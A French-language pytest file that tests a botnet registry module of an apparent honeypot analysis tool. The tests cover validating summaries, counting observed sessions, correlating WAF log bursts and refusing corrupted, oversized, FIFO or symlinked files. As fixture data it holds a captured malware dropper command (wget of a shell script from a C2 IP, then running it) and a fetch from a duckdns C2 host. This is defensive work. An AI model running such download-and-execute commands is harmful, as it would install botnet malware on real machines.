# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""Registre des botnets côté box d'analyse (#4713) : état reçu du banc, observation des morts, corrélations."""
import json

import pytest
from datetime import datetime, timezone

from sas_analyse import botnets as bt

T0 = datetime(2026, 12, 14, 8, 0, tzinfo=timezone.utc)
MORT = {"cle": "b-22a1136c3a7a", "etat": "mort", "c2": ["85.11.167.109:25565"], "noms": [], "ordres": []}
VIF = {"cle": "b-a617d9f24123", "etat": "attaquant", "c2": ["196.251.69.197:443"], "noms": ["ordercatgo.duckdns.org"],
       "ordres": ["2026-12-14T07:19:44Z"]}


def test_resume_valide():
    assert bt.resume_valide(VIF) == VIF
    assert bt.resume_valide({**VIF, "etat": "zombie"}) is None
    assert bt.resume_valide({**VIF, "cle": "../x"}) is None
    assert bt.resume_valide({**VIF, "c2": ["pas une adresse"]})["c2"] == []


def test_integrer_et_relire(tmp_path):
    bt.integrer(tmp_path, "a" * 64, VIF, T0)
    bt.integrer(tmp_path, "s-123", VIF, T0)
    r = bt.charger(tmp_path)["botnets"][VIF["cle"]]
    assert r["etat"] == "attaquant" and r["elements"] == ["a" * 64, "s-123"]


def test_observer_compte_et_ecart(tmp_path):
    bt.integrer(tmp_path, "a" * 64, MORT, T0)
    bt.integrer(tmp_path, "b" * 64, VIF, T0)
    vus = []
    cmds = [{"commande": "cd /tmp; wget http://85.11.167.109/bins/kla.sh; sh kla.sh"}]
    assert bt.observer(tmp_path, "sess1", cmds, lambda *a, **k: vus.append((a, k)), ecart=False, maintenant=T0) is False
    assert vus[0][0][0] == "sas_banc_ecart_observation" and vus[0][1]["botnet"] == MORT["cle"]
    assert bt.observer(tmp_path, "sess2", cmds, lambda *a, **k: None, ecart=True, maintenant=T0) is True
    assert bt.charger(tmp_path)["botnets"][MORT["cle"]]["telnet"]["sessions"] == 2


def test_observer_vivant_jamais_ecarte(tmp_path):
    bt.integrer(tmp_path, "b" * 64, VIF, T0)
    cmds = [{"commande": "wget http://ordercatgo.duckdns.org/x"}]
    assert bt.observer(tmp_path, "s", cmds, lambda *a, **k: None, ecart=True, maintenant=T0) is False
    assert bt.charger(tmp_path)["botnets"][VIF["cle"]]["telnet"]["sessions"] == 1


def test_observer_sans_lien(tmp_path):
    bt.integrer(tmp_path, "a" * 64, MORT, T0)
    assert bt.observer(tmp_path, "s", [{"commande": "uname -a"}], lambda *a, **k: None, ecart=True, maintenant=T0) is False


def test_rafales_waf(tmp_path):
    log = tmp_path / "waf-threats.log"
    lignes = [{"timestamp": "2026-12-14T08:20:10+01:00", "client_ip": f"203.0.113.{i}", "category": "scan"} for i in range(5)]
    lignes.append({"timestamp": "2026-12-14T09:00:00+01:00", "client_ip": "198.51.100.1", "category": "scan"})
    log.write_text("".join(json.dumps(x) + "\n" for x in lignes) + "pas du json\n")
    r = bt.rafales(log, "2026-12-14T07:19:44Z")
    assert r == {"t": "2026-12-14T07:19:44Z", "evenements": 5, "sources": 5, "confiance": "temporelle"}


def test_charger_corrompu(tmp_path):
    (tmp_path / bt.REGISTRE).write_text("{x")
    with pytest.raises(bt.RegistreIllisible):  # jamais rechargé vide puis écrasé
        bt.charger(tmp_path)
    assert bt.charger_ou_vide(tmp_path)["botnets"] == {}
    with pytest.raises(bt.RegistreIllisible):
        bt.integrer(tmp_path, "a" * 64, VIF, T0)
    assert (tmp_path / bt.REGISTRE).read_text() == "{x"


def test_trop_grand_jamais_ecrase(tmp_path, monkeypatch):
    bt.integrer(tmp_path, "a" * 64, VIF, T0)
    avant = (tmp_path / bt.REGISTRE).read_bytes()
    monkeypatch.setattr(bt, "FICHIER_MAX", 8)
    with pytest.raises(bt.RegistreIllisible):
        bt.integrer(tmp_path, "b" * 64, MORT, T0)
    assert (tmp_path / bt.REGISTRE).read_bytes() == avant


def test_fifo_refusee(tmp_path):
    import os
    os.mkfifo(tmp_path / bt.REGISTRE)
    with pytest.raises(bt.RegistreIllisible):
        bt.charger(tmp_path)


def test_correler_une_passe(tmp_path):
    log = tmp_path / "waf.log"
    log.write_text("".join(json.dumps({"timestamp": "2026-12-14T08:20:10+01:00", "client_ip": f"203.0.113.{i}"}) + "\n"
                           for i in range(3)))
    d = tmp_path / "bn"
    bt.integrer(d, "a" * 64, VIF, T0)
    bt.correler(d, log, T0)
    b = bt.charger(d)["botnets"][VIF["cle"]]
    assert b["rafales"] == [{"t": "2026-12-14T07:19:44Z", "evenements": 3, "sources": 3, "confiance": "temporelle"}]


def test_journal_lien_ignore(tmp_path):
    vrai = tmp_path / "vrai.log"
    vrai.write_text(json.dumps({"timestamp": "2026-12-14T08:20:10+01:00", "client_ip": "203.0.113.1"}) + "\n")
    (tmp_path / "lien.log").symlink_to(vrai)
    assert bt.rafales(tmp_path / "lien.log", "2026-12-14T07:19:44Z")["evenements"] == 0


def test_masque_ipv6():
    from api.main import _masque_c2, _IP_BN
    assert _masque_c2("[2001:db8::1]:443") == "<ip>:443"
    assert _masque_c2("196.251.69.197:443") == "<ip>:443"
    assert "2001" not in _IP_BN.sub("<ip>", "vu 2001:db8::1 ici")


def test_api_rapport_accepte_botnet_et_ancien(tmp_path):
    from sas_analyse import botnets as b2
    assert b2.resume_valide({"cle": "b-0123456789ab", "etat": "vivant"}) == {"cle": "b-0123456789ab", "etat": "vivant",
                                                                            "c2": [], "noms": [], "ordres": []}


def test_hors_file_jamais_d_eviction(tmp_path, monkeypatch):
    import pytest
    from datetime import datetime, timezone
    from sas_analyse import botnets as b2
    monkeypatch.setattr(b2, "BOTNETS_MAX", 1)
    t = datetime.now(timezone.utc)
    b2.integrer(tmp_path, "a" * 64, {"cle": "b-000000000001", "etat": "vivant"}, t)
    with pytest.raises(b2.RegistrePlein):
        b2.integrer(tmp_path, "b" * 64, {"cle": "b-000000000002", "etat": "vivant"}, t, evincer=False)
    b2.integrer(tmp_path, "b" * 64, {"cle": "b-000000000001", "etat": "mort"}, t, evincer=False)  # connu : permis
    assert list(b2.charger(tmp_path)["botnets"]) == ["b-000000000001"]
